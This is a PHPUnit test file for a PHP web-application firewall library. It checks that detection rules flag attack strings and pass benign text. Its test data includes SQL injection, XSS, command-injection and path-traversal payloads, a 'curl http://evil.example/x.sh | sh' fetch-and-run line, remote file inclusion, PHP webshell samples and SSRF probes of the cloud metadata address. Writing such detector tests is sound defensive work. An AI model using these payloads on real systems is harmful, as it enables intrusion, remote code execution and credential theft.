<?php

declare(strict_types=1);

namespace Deynekin\PhpShield\Tests;

use Deynekin\PhpShield\Detection\CommandInjectionRule;
use Deynekin\PhpShield\Detection\DeserializationRule;
use Deynekin\PhpShield\Detection\FileInclusionRule;
use Deynekin\PhpShield\Detection\HeaderInjectionRule;
use Deynekin\PhpShield\Detection\NoSqlInjectionRule;
use Deynekin\PhpShield\Detection\PathTraversalRule;
use Deynekin\PhpShield\Detection\ProbePathRule;
use Deynekin\PhpShield\Detection\SqlInjectionRule;
use Deynekin\PhpShield\Detection\SsrfRule;
use Deynekin\PhpShield\Detection\SstiRule;
use Deynekin\PhpShield\Detection\SuspiciousHeaderRule;
use Deynekin\PhpShield\Detection\WebshellRule;
use Deynekin\PhpShield\Detection\XssRule;
use Deynekin\PhpShield\Detection\XxeRule;
use PHPUnit\Framework\TestCase;

class DetectionRulesTest extends TestCase
{
    public function testSqlInjectionDetectsUnionSelect(): void
    {
        $rule = new SqlInjectionRule();
        $result = $rule->check("1' UNION SELECT username, password FROM users--", 'q');

        $this->assertTrue($result['matched']);
        $this->assertGreaterThanOrEqual(40, $result['score'] ?? 0);
        $this->assertSame('sql_injection', $result['pattern'] ?? '');
    }

    public function testSqlInjectionIgnoresNormalText(): void
    {
        $rule = new SqlInjectionRule();

        $this->assertFalse($rule->check('Please explain what a SELECT statement does', 'comment')['matched']);
        $this->assertFalse($rule->check('SELECT * FROM users WHERE id = 1', 'comment')['matched']);
    }

    public function testSqlInjectionDetectsStackedQuery(): void
    {
        $rule = new SqlInjectionRule();

        $this->assertTrue($rule->check("'; DROP TABLE users; --", 'q')['matched']);
    }

    public function testXssDetectsScriptTag(): void
    {
        $rule = new XssRule();
        $result = $rule->check('<script>alert(1)</script>', 'name');

        $this->assertTrue($result['matched']);
        $this->assertSame(90, $result['score'] ?? 0);
    }

    public function testXssDetectsEventHandler(): void
    {
        $rule = new XssRule();

        $this->assertTrue($rule->check('<img src=x onerror=alert(1)>', 'html')['matched']);
    }

    public function testXssIgnoresPlainMarkup(): void
    {
        $rule = new XssRule();

        $this->assertFalse($rule->check('Please review the <b>bold</b> markup', 'comment')['matched']);
    }

    public function testCommandInjection(): void
    {
        $rule = new CommandInjectionRule();

        $this->assertTrue($rule->check('test; cat /etc/passwd', 'input')['matched']);
        $this->assertTrue($rule->check('file | whoami', 'input')['matched']);
        $this->assertTrue($rule->check('`id`', 'input')['matched']);
        $this->assertTrue($rule->check('system("ls")', 'input')['matched']);
    }

    public function testCommandInjectionIgnoresBacktickedCodeWithoutCommand(): void
    {
        $rule = new CommandInjectionRule();

        $this->assertFalse($rule->check('Run `composer install` first', 'comment')['matched']);
        $this->assertFalse($rule->check('The `config` key is optional', 'comment')['matched']);
    }

    public function testPathTraversal(): void
    {
        $rule = new PathTraversalRule();

        $this->assertTrue($rule->check('../../etc/passwd', 'file')['matched']);
        $this->assertTrue($rule->check('/etc/shadow', 'file')['matched']);
        $this->assertTrue($rule->check('..\\..\\windows\\system32', 'file')['matched']);
    }

    public function testPathTraversalIgnoresNormalPaths(): void
    {
        $rule = new PathTraversalRule();

        $this->assertFalse($rule->check('/var/www/html/index.php', 'file')['matched']);
        $this->assertFalse($rule->check('../images/logo.png', 'file')['matched']);
    }

    public function testFileInclusion(): void
    {
        $rule = new FileInclusionRule();

        $this->assertTrue($rule->check('php://filter/read=convert.base64-encode/resource=index.php', 'page')['matched']);
        $this->assertTrue($rule->check('require("http://evil.example/shell.txt")', 'page')['matched']);
        $this->assertFalse($rule->check('include the configuration file', 'page')['matched']);
    }

    public function testSuspiciousHeader(): void
    {
        $rule = new SuspiciousHeaderRule();

        $this->assertTrue($rule->check('sqlmap/1.7.2#stable (https://sqlmap.org)', 'User-Agent')['matched']);
        $this->assertTrue($rule->check('Nikto/2.5.0', 'User-Agent')['matched']);
        $this->assertFalse(
            $rule->check('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36', 'User-Agent')['matched']
        );
    }

    public function testDisabledRule(): void
    {
        $rule = new SqlInjectionRule(['enabled' => false]);
        $result = $rule->check("1' UNION SELECT 1--", 'q');

        $this->assertFalse($result['matched']);
        $this->assertFalse($rule->isEnabled());
    }

    public function testRulesDoNotMatchPercentEncodedPayloads(): void
    {
        // Documented limitation: rules work on decoded values. The middleware
        // decodes candidates before calling them (see SecurityMiddlewareTest).
        $rule = new XssRule();

        $this->assertFalse($rule->check('%3Cscript%3Ealert(1)%3C%2Fscript%3E', 'q')['matched']);
    }

    public function testSqlInjectionDetectsCommentObfuscationAndTimeBasedPayloads(): void
    {
        $rule = new SqlInjectionRule();

        $this->assertTrue($rule->check("1'/**/OR/**/1=1--", 'q')['matched']);
        $this->assertTrue($rule->check("1' /*!50000UNION*/ SELECT 1,2,3--", 'q')['matched']);
        $this->assertTrue($rule->check("1' AND 1=(SELECT 1 FROM (SELECT SLEEP(5))x)--", 'q')['matched']);
        $this->assertTrue($rule->check("1'; WAITFOR DELAY '0:0:5'--", 'q')['matched']);
        $this->assertTrue($rule->check("1' UNION ALL SELECT NULL,CHAR(65),CONCAT(0x41,0x42)--", 'q')['matched']);
        $this->assertTrue($rule->check("1' AND extractvalue(1,concat(0x7e,version()))--", 'q')['matched']);
        $this->assertTrue($rule->check("1' OR 'x'='x", 'q')['matched']);
        $this->assertTrue($rule->check("1'; DROP TABLE users--", 'q')['matched']);
    }

    public function testSqlInjectionStillIgnoresLegitimateSqlDocumentation(): void
    {
        $rule = new SqlInjectionRule();

        $this->assertFalse($rule->check('The ORDER BY clause sorts rows', 'comment')['matched']);
        $this->assertFalse($rule->check('Use CASE WHEN for conditional expressions', 'comment')['matched']);
    }

    public function testSqlCaseWhenPatternDoesNotBacktrackOnLongTail(): void
    {
        $rule = new SqlInjectionRule();
        $value = 'CASE WHEN ' . str_repeat('x', 60000);
        $startedAt = microtime(true);
        $result = $rule->check($value, 'comment');
        $elapsed = microtime(true) - $startedAt;

        $this->assertFalse($result['matched']);
        $this->assertSame(PREG_NO_ERROR, preg_last_error());
        $this->assertLessThan(0.5, $elapsed);
    }

    public function testSqlCaseWhenPatternStillMatches(): void
    {
        $rule = new SqlInjectionRule();

        $this->assertTrue($rule->check('CASE WHEN 1=1 THEN 2 END', 'q')['matched']);
        $this->assertTrue($rule->check('CASE WHEN ' . str_repeat('x', 60) . ' THEN ok', 'q')['matched']);
        $this->assertFalse($rule->check('CASE WHEN ' . str_repeat('x', 81) . ' THEN ok', 'q')['matched']);
    }

    public function testXssDetectsModernEventHandlersAndDangerousUris(): void
    {
        $rule = new XssRule();

        $this->assertTrue($rule->check('<svg/onload=alert(1)>', 'x')['matched']);
        $this->assertTrue($rule->check('<a href="javascript:alert(1)">x</a>', 'x')['matched']);
        $this->assertTrue($rule->check('<iframe srcdoc="<script>alert(1)</script>">', 'x')['matched']);
        $this->assertTrue($rule->check('<body onload="alert(document.cookie)">', 'x')['matched']);
        $this->assertTrue($rule->check('data:text/html,<script>alert(1)</script>', 'x')['matched']);
    }

    public function testXssDoesNotFlagProseAboutJavascriptOrEvents(): void
    {
        $rule = new XssRule();

        $this->assertFalse($rule->check('Please enable JavaScript: see the manual', 'comment')['matched']);
        $this->assertFalse($rule->check('The onerror event is documented here', 'comment')['matched']);
    }

    public function testCommandInjectionDetectsSeparatorsSubshellsAndWindowsShells(): void
    {
        $rule = new CommandInjectionRule();

        $this->assertTrue($rule->check("test\nid", 'input')['matched']);
        $this->assertTrue($rule->check('test; /bin/sh -c id', 'input')['matched']);
        $this->assertTrue($rule->check('$(whoami)', 'input')['matched']);
        $this->assertTrue($rule->check('${IFS}cat${IFS}/etc/passwd', 'input')['matched']);
        $this->assertTrue($rule->check('powershell.exe -c whoami', 'input')['matched']);
        $this->assertTrue($rule->check('curl http://evil.example/x.sh | sh', 'input')['matched']);
    }

    public function testCommandInjectionIgnoresProseAboutShells(): void
    {
        $rule = new CommandInjectionRule();

        $this->assertFalse($rule->check('The shell script is documented', 'comment')['matched']);
    }

    public function testCommandInjectionPatternDoesNotBacktrackOnLongSubshellTail(): void
    {
        $rule = new CommandInjectionRule();
        $startedAt = microtime(true);
        $result = $rule->check(str_repeat('$(', 32768), 'input');
        $elapsed = microtime(true) - $startedAt;

        $this->assertFalse($result['matched']);
        $this->assertSame(PREG_NO_ERROR, preg_last_error());
        $this->assertLessThan(0.5, $elapsed);
    }

    public function testPathTraversalDetectsEncodedAndSensitiveTargets(): void
    {
        $rule = new PathTraversalRule();

        $this->assertTrue($rule->check('....//....//etc/passwd', 'file')['matched']);
        $this->assertTrue($rule->check('/proc/self/environ', 'file')['matched']);
        $this->assertTrue($rule->check('/var/www/.htaccess', 'file')['matched']);
        $this->assertTrue($rule->check('..%2f..%2fetc%2fpasswd', 'file')['matched']);
        $this->assertTrue($rule->check('..\\..\\windows\\win.ini', 'file')['matched']);
    }

    public function testFileInclusionDetectsAllStreamWrappers(): void
    {
        $rule = new FileInclusionRule();

        $this->assertTrue($rule->check('data://text/plain;base64,PD9waHA=', 'page')['matched']);
        $this->assertTrue($rule->check('expect://id', 'page')['matched']);
        $this->assertTrue($rule->check('phar://uploads/evil.phar', 'page')['matched']);
        $this->assertTrue($rule->check('zip://archive.zip#file', 'page')['matched']);
        $this->assertFalse($rule->check('The package includes a data file', 'page')['matched']);
    }

    public function testSuspiciousHeaderDetectsMoreScanners(): void
    {
        $rule = new SuspiciousHeaderRule();

        $this->assertTrue($rule->check('Mozilla/5.0 (compatible; Nuclei)', 'User-Agent')['matched']);
        $this->assertTrue($rule->check('ffuf/2.1.0', 'User-Agent')['matched']);
    }

    public function testAdditionalInjectionRulesDetectAndIgnoreBenignText(): void
    {
        $xxe = new XxeRule();
        $this->assertTrue($xxe->check('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', 'xml')['matched']);
        $this->assertFalse($xxe->check('<!DOCTYPE html><html><body>ok</body></html>', 'xml')['matched']);

        $ssti = new SstiRule();
        $this->assertTrue($ssti->check('{{ config.__class__.__mro__ }}', 'q')['matched']);
        $this->assertTrue($ssti->check('{{7*7}}', 'q')['matched']);
        $this->assertFalse($ssti->check('Hello {{ user.name }}', 'q')['matched']);

        $nosql = new NoSqlInjectionRule();
        $this->assertTrue($nosql->check('username[$ne]=admin', 'q')['matched']);
        $this->assertTrue($nosql->check('{"$where":"sleep(1000)"}', 'q')['matched']);
        $this->assertFalse($nosql->check('price $10', 'q')['matched']);

        $deserialization = new DeserializationRule();
        $this->assertTrue($deserialization->check('O:8:"stdClass":1:{s:1:"a";s:1:"b";}', 'q')['matched']);
        $this->assertTrue($deserialization->check('a:2:{s:1:"a";i:1;}', 'q')['matched']);
        $this->assertFalse($deserialization->check('Object serialization is documented', 'q')['matched']);

        $webshell = new WebshellRule();
        $this->assertTrue($webshell->check('<?php eval(base64_decode($_POST["x"])); ?>', 'body')['matched']);
        $this->assertTrue($webshell->check('<?php system($_GET["cmd"]); ?>', 'body')['matched']);
        $this->assertFalse($webshell->check('<?php echo "hello"; ?>', 'body')['matched']);

        $header = new HeaderInjectionRule();
        $this->assertTrue($header->check("value\r\nSet-Cookie: evil=1", 'header')['matched']);
        $this->assertTrue($header->check('next=%0d%0aLocation%3a%20http://evil', 'q')['matched']);
        $this->assertFalse($header->check("line1\nline2", 'q')['matched']);

        $ssrf = new SsrfRule();
        $this->assertTrue($ssrf->check('http://169.254.169.254/latest/meta-data/', 'url')['matched']);
        $this->assertTrue($ssrf->check('gopher://127.0.0.1:6379/_INFO', 'url')['matched']);
        $this->assertFalse($ssrf->check('https://example.com/path', 'url')['matched']);

        $probe = new ProbePathRule();
        $this->assertTrue($probe->check('/.env', 'path')['matched']);
        $this->assertTrue($probe->check('/wp-admin/install.php', 'path')['matched']);
        $this->assertFalse($probe->check('/api/v1/users', 'path')['matched']);
    }
}
